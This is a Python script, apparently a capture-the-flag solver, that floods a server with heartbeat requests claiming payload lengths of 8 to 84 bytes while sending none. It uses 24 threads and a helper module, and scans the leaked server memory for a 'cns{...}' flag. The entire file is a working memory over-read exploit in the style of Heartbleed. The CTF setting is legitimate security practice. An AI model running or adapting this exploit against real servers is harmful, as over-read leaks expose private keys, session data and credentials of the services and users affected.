#!/usr/bin/env python3
"""Concurrent leak hunt: pool leaked bytes from many heartbeats and look for a flag."""
import re, sys, time, threading, queue
import probe2 as P

FLAG = re.compile(rb"cns\{[^}]*\}")
found = []
lock = threading.Lock()
count = [0]
sizes = [84, 80, 60, 40, 20, 8]


def worker(sz_iter):
    while True:
        try:
            idx = next(sz_iter)
        except StopIteration:
            return
        claimed = sizes[idx % len(sizes)]
        hb = b"\x01" + P.u16(claimed)          # no payload, no padding
        try:
            r, pt = P.raw(hb)
        except Exception:
            continue
        if not isinstance(pt, bytes):
            continue
        with lock:
            count[0] += 1
            m = FLAG.search(pt)
            if m:
                found.append(m.group())
                print("FLAG", m.group().decode(), flush=True)
            # also look for any long printable run containing 'cns'
            if b"cns" in pt:
                print("cns substring in leak:", pt.hex(), flush=True)


def main():
    N = int(sys.argv[1]) if len(sys.argv) > 1 else 4000
    it = iter(range(N))
    threads = [threading.Thread(target=worker, args=(it,)) for _ in range(24)]
    t0 = time.time()
    for t in threads: t.start()
    for t in threads: t.join()
    print(f"done {count[0]} heartbeats in {time.time()-t0:.0f}s, flags={found}")


if __name__ == "__main__":
    main()
